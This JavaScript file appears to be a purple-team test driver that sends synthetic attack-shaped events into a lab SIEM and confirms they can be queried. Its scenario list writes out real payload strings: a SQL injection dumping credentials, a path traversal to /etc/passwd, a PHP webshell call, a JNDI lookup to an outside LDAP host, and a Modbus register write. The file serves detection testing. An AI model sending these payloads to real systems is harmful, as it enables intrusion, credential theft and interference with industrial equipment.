// Copyright (c) 2026 TUM Trust Security. All rights reserved.
// Copyright (c) 2026 Pasit Boonpanase and Patchanon Wongtangton. All rights reserved.
// Licensed under the GNU Affero General Public License v3.0 (AGPL-3.0-or-later). See LICENSE in the project root for license information.

// Purple exercise driver: replays synthetic, attack-shaped telemetry into the lab SIEM and checks it all lands.
// Every event is tagged [SYNTHETIC] in its payload and carries purple_exercise_id / synthetic=true attributes,
// so it can never be mistaken for real traffic. Addresses come from the documentation ranges (RFC 5737).
// Exit code 0 only when every event was ingested and is queryable.

const base = process.env.SIEM_URL ?? 'http://siem:5200';
const password = process.env.SIEM_PASSWORD;
const exerciseId = process.env.PURPLE_EXERCISE_ID;
if (!password || !exerciseId) {
  console.error('SIEM_PASSWORD and PURPLE_EXERCISE_ID are required (run-lab.sh sets them).');
  process.exit(2);
}

// ponytail: string-shaped payloads only, no live exploit targets; add vulnerable target containers when a scenario needs real traffic.
const scenarios = [
  { eventName: 'HTTP.EXPLOIT.SQLI', target: 'nginx', clientIp: '198.51.100.10', httpMethod: 'GET', requestPath: '/shop/item', payload: "GET /shop/item?id=1' UNION SELECT username,password FROM users--" },
  { eventName: 'HTTP.EXPLOIT.PATH_TRAVERSAL', target: 'nginx', clientIp: '198.51.100.11', httpMethod: 'GET', requestPath: '/static', payload: 'GET /static/../../../../etc/passwd' },
  { eventName: 'PHP.WEBSHELL.EXEC', target: 'php', clientIp: '198.51.100.12', httpMethod: 'POST', requestPath: '/uploads/img.php', payload: 'POST /uploads/img.php cmd=system($_GET["c"])' },
  { eventName: 'JAVA.JNDI.LOOKUP', target: 'java', clientIp: '198.51.100.13', httpMethod: 'GET', requestPath: '/api/search', payload: 'User-Agent: ${jndi:ldap://203.0.113.50/a}' },
  { eventName: 'OT.MODBUS.WRITE', target: 'ot-honeypot', clientIp: '198.51.100.14', httpMethod: null, requestPath: null, payload: 'modbus fc=16 write_multiple_registers unit=1 register=40001 value=9999' },
];

async function call(path, init = {}, token) {
  const res = await fetch(`${base}${path}`, {
    ...init,
    headers: { 'Content-Type': 'application/json', ...(token ? { Authorization: `Bearer ${token}` } : {}) },
  });
  if (!res.ok) throw new Error(`${init.method ?? 'GET'} ${path} -> ${res.status} ${await res.text()}`);
  return res.json();
}

const { token } = await call('/api/auth/login', { method: 'POST', body: JSON.stringify({ username: 'admin', password }) });
if (!token) throw new Error('login returned no token');

const ingested = [];
for (const s of scenarios) {
  const entry = {
    eventName: s.eventName,
    clientIp: s.clientIp,
    httpMethod: s.httpMethod,
    requestPath: s.requestPath,
    payloadSanitized: `[SYNTHETIC] exercise=${exerciseId} target=${s.target} ${s.payload}`,
    attributes: { purple_exercise_id: exerciseId, synthetic: 'true', purple_target: s.target },
  };
  const r = await call('/api/logs/ingest', { method: 'POST', body: JSON.stringify(entry) }, token);
  if (!r.logId) throw new Error(`ingest of ${s.eventName} returned no logId`);
  ingested.push({ eventName: s.eventName, logId: r.logId, sigmaMatches: r.sigmaMatchesCount ?? 0 });
}

// The query store is fed asynchronously from the ledger: give it a short catch-up window.
const query = encodeURIComponent(`"exercise=${exerciseId}"`);
const want = new Set(ingested.map((e) => e.logId));
let found = new Set();
for (const deadline = Date.now() + 60_000; Date.now() < deadline && found.size < want.size; ) {
  const q = await call(`/api/logs/query?query=${query}&limit=100`, {}, token);
  found = new Set((q.items ?? []).map((i) => i.logId).filter((id) => want.has(id)));
  if (found.size < want.size) await new Promise((r) => setTimeout(r, 2000));
}

const missing = ingested.filter((e) => !found.has(e.logId)).map((e) => e.eventName);
console.log(JSON.stringify({ exerciseId, ingested: ingested.length, queryable: found.size, missing, events: ingested }, null, 2));
process.exit(missing.length === 0 ? 0 : 1);
